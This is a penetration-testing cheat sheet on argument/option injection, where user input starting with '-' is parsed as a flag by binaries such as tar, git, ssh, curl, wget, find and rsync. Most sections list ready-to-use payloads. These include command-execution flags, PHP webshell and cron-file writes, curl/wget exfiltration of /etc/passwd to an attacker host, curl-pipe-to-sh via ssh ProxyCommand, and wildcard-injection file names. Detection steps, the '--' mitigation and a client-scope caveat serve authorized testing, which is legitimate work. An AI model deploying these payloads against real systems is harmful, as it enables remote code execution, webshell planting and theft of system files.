# Argument / Option Injection

The "quiet cousin" of command injection. The app runs a binary via an **argv array**
(no shell), so `;`/`|`/`` ` `` are inert *data* — but you still control one argument,
and if it starts with `-`/`--` the binary's own option parser treats it as a **flag**.
Many everyday binaries have a flag that runs a command, reads/writes a file, or
changes a path. This is the GTFOBins mindset applied to web input.

Sources: [PayloadsAllTheThings — Argument Injection](https://swisskyrepo.github.io/PayloadsAllTheThings/Argument%20Injection/),
[0xn3va cheat sheet — Argument Injection](https://0xn3va.gitbook.io/cheat-sheets/web-application/command-injection/argument-injection),
[Snyk — argument injection in git & mercurial](https://snyk.io/blog/argument-injection-when-using-git-and-mercurial/),
[Sonar — argument injection in developer tools / VS Code](https://www.sonarsource.com/blog/securing-developer-tools-argument-injection-in-vscode/),
[staaldraad — argument injection](https://staaldraad.github.io/post/2019-11-24-argument-injection/),
[GTFOBins](https://gtfobins.github.io/), [the "end of options" writeup](https://nesbitt.io/2026/07/21/end-of-options.html).

Legend: `‹…›` placeholder · `▸` technique · `⚑` gotcha · `★` high-signal.

---

## How it works & how to detect it

The vulnerable pattern (note: **no shell**, often `escapeshellarg`-"safe"):
```php
exec(['tar', 'cf', 'out.tar', $userControlledFilename]);   // argv array
```
`escapeshellarg()`/array-exec neutralises metacharacters, so classic CI fails — but
the value is still placed as its own argv element. If `$userControlledFilename` is
`--checkpoint-action=exec=sh`, `tar` parses it as an option.

**Detect:**
1. **Does a leading `-`/`--` change behaviour?** Send `--version`, `--help`, a known
   benign flag; watch for different output, an error, or a usage banner.
2. **Which binary?** From error messages, feature name ("clone repo", "make archive",
   "download URL"), or timing. Then look it up on [GTFOBins](https://gtfobins.github.io/)
   for the command/file-write/file-read capability.
3. **Is `--` present?** If the app inserts `--` before your value, option parsing is
   stopped → not exploitable via options (it mitigates). If not, you're likely in.
4. **Where does your arg sit?** First positional vs last matters (some options must
   precede the subcommand/URL).

⚑ **`escapeshellarg()` ≠ safe.** It stops metacharacter injection, **not** option
injection — the Snyk/Sonar research is entirely about this gap. "We use parameterized
exec" is not a complete defence.

---

## §A — Command-execution options (straight to RCE)

**▸ tar ★** — checkpoint hook / to-command / compress-program run commands.
```
--checkpoint=1 --checkpoint-action=exec=sh\ shell.sh          (split as two args)
tar cf x.tar --checkpoint=1 --checkpoint-action=exec="id"  foo
tar xf archive.tar --to-command='id'
tar xf /dev/null --use-compress-program='id'
```
Only GNU tar. As filenames this is **wildcard injection** (`§G`, `02` §9).

**▸ find ★** — `-exec`/`-execdir` run a command per match.
```
. -exec sh -c 'id' \; -quit        . -execdir sh -c 'id' \; -quit
```

**▸ ssh ★** — a hyphen-prefixed host becomes an ssh option; `ProxyCommand`/
`LocalCommand` run commands (root of docker **CVE-2019-13139**).
```
-oProxyCommand=id;                 ssh '-oProxyCommand=touch /tmp/pwn' x@x
-oProxyCommand=;id;                -oProxyCommand="curl ‹YOUR-HOST›|sh"
```
Also `authorized_keys` `command="…"` and `ssh_config` `PermitLocalCommand`/
`LocalCommand` where you influence those files.

**▸ git ★** — the richest target; clone/fetch/ls-remote of a user URL:
```
git clone 'ext::sh -c id'                              (ext:: transport helper)
git clone --upload-pack='id #' repo
git ls-remote --upload-pack='id >&2 #' main
git fetch main --upload-pack='id >&2 #'
git push --receive-pack='id' user/repo main            (also --exec=)
git -c core.sshCommand='id' clone git@h:u/r.git
git -c core.pager='id #' grep --open-files-in-pager .
git -c core.gitProxy='./pwn.sh' clone git://x/x
git clone -c core.hooksPath=/tmp/hooks ‹repo›          (hooks run on clone)
```
⚑ `ext::`/`git-remote-ext` is disabled by default in modern git, but
`--upload-pack`/`-c core.*` still work. See Snyk/Sonar writeups.

**▸ wget `--use-askpass`** — runs the askpass helper as a command.
```
--use-askpass=id http://0/            --use-askpass=/tmp/cmd.sh http://0/
```

**▸ zip `--unzip-command` / archivers** — shell out on test/extract.
```
zip x.zip ‹file› -T --unzip-command='sh -c id'
```

**▸ rsync `-e` / `--rsh`** — remote-shell command.
```
rsync -e 'sh -c id' x::            rsync --rsh='sh -c id' host::mod dst
```

**▸ tcpdump `-z`** — post-rotate command (needs `-G`/`-W`).
```
tcpdump -i lo -w /tmp/x -G 1 -W 1 -z /tmp/rotate.sh
```

**▸ awk / gawk** — `BEGIN{system()}` if you control the program text.
```
awk 'BEGIN{system("id")}' /dev/null
awk 'BEGIN{system(sprintf("cmd%carg",32))}'          (spaceless)
```

**▸ Package managers (supply-chain subset)** — installing attacker-named/controlled
deps runs hooks: `pip`/`setup.py cmdclass`, `npm` `preinstall`/`postinstall`,
`gem`/gemspec, `bundler`, `composer`, `terraform` provider/`data "external"`,
`maven` groovy plugin. Relevant when the app runs `pip install ‹userpkg›` etc.

## §B — File-write options (webshell / cron / key drop → RCE)

**▸ curl `-o` / `--output` ★** — write the response anywhere the process can.
```
http://‹YOUR-HOST›/shell.php -o /var/www/html/shell.php
```
**▸ curl `-K` / `--config`** — read *all* curl options from an attacker file (layered
option injection).
```
http://x/ -K /tmp/attacker.conf       (conf contains output=/etc/cron.d/x, url=…)
```
**▸ wget `-O` / `--output-document`** — overwrite a file (cron, authorized_keys).
```
-O /etc/cron.d/x http://‹YOUR-HOST›/job
```
**▸ git `--output=` / `git log --output` / `git blame --output`** — create/truncate a
file at an arbitrary path.
```
git log --output=/var/www/html/.x --format='<?php system($_GET[0]);?>'
```
**▸ find `-fprintf`** — write arbitrary content to a file.
```
. -fprintf /var/www/html/x.php '<?php system($_GET[0]);?>' -quit
```

## §C — File-read / exfil options

**▸ curl file-read & exfil ★.**
```
curl file:///etc/passwd                                (local read → response)
curl --data @/etc/passwd http://‹YOUR-HOST›/           (POST a local file)
curl -F 'f=@/etc/passwd' http://‹YOUR-HOST›/
curl --upload-file /etc/passwd http://‹YOUR-HOST›/
```
**▸ wget exfil.**
```
--post-file=/etc/passwd http://‹YOUR-HOST›/
--input-file=/etc/passwd http://0/
```
**▸ git `--no-index` diff** — read files outside the repo / confirm existence.
```
git diff --no-index /dev/null /etc/passwd        git diff /dev/null ‹outside-file›
```
**▸ tar/zip member selection** — `-T ‹listfile›` / `@listfile` to add arbitrary files
to an archive you later download.

## §D — SSRF / network-pivot options

**▸ git `-c http.proxy=`** — route clone through your host (SSRF/credential capture).
```
git clone -c http.proxy=http://‹YOUR-HOST›:8080 -- ‹repo› dst
```
**▸ curl / wget protocol & resolve** — `--resolve`, `gopher://`, `dict://`, `file://`,
`--interface` to reach internal services (overlaps with SSRF skill).

---

## §E — Chrome/Electron/dev-tool argument injection

Modern "open in browser / editor / headless render" features pass a user URL/path as
argv to Chrome/Electron/VS Code.
```
chrome '--gpu-launcher="id>/tmp/foo"'
‹browser› --app=... --no-sandbox ... (chain to RCE per Sonar's VS Code research)
```
See [Sonar — argument injection in VS Code](https://www.sonarsource.com/blog/securing-developer-tools-argument-injection-in-vscode/).

---

## §F — WorstFit / best-fit unicode (Windows)

Full-width characters that normalise to ASCII *after* validation let you smuggle
quotes/flags past Windows argument handling.
```
＂ --use-askpass=calc ＂          (full-width quotes → ASCII " at the ANSI layer)
```
[Orange Tsai — WorstFit](https://blog.orange.tw/posts/2025-01-worstfit-unveiling-hidden-transformers-of-windows-ansi/).

---

## §G — Wildcard injection (argument injection via filenames)

When an admin script runs a fixed command with a glob in a directory you can write to
(e.g. `tar czf b.tar *`, `chown -R u *`, `rsync * dst`), **create files whose names
are options**. The shell's glob expands them into the command as flags — no
metacharacters, no shell injection needed.
```
# in a dir you control, so `tar czf backup.tar *` becomes exploitable:
touch -- '--checkpoint=1'
touch -- '--checkpoint-action=exec=sh shell.sh'
echo 'id' > shell.sh
# chown/rsync wildcards similarly: --reference=, -R, -e=…
```
See [GTFOBins](https://gtfobins.github.io/) per-binary, and `02` §9.

---

## The `--` mitigation (and testing for it)

POSIX `--` ends option parsing; everything after is a positional/filename:
```
tar cf out.tar -- ‹userfile›        git clone -- ‹userrepo› dst
curl -- ‹userurl›                   (NB: some binaries' URLs still re-parse)
```
- **Test:** does the app insert `--` before your value? If **yes** and the binary
  honours it, option smuggling is dead. If **no**, you're likely exploitable.
- ⚑ `--` is not universal: a few tools parse sub-arguments independently, and some
  (older) ignore `--`. ssh treats a hyphen *username/host* as an option even with
  care. Verify per binary.

---

## Workflow

1. Confirm it's an **argv sink** (metachars inert; leading `-` changes behaviour).
2. Identify the **binary** (errors/feature) → look up its dangerous flags
   (GTFOBins + tables above).
3. Pick the capability you need: **command-exec** (§A) → RCE; **file-write** (§B) →
   webshell/cron; **file-read** (§C) → secrets; **SSRF** (§D).
4. Mind argv position and `--`; use a benign proof (`--version`, write a harmless
   file, read a benign file) before weaponizing.

> Argument injection is frequently missed by scanners and by "we use safe exec"
> reviews — a high-signal area. Keep writes/reads benign and in scope until impact is
> agreed with the client.
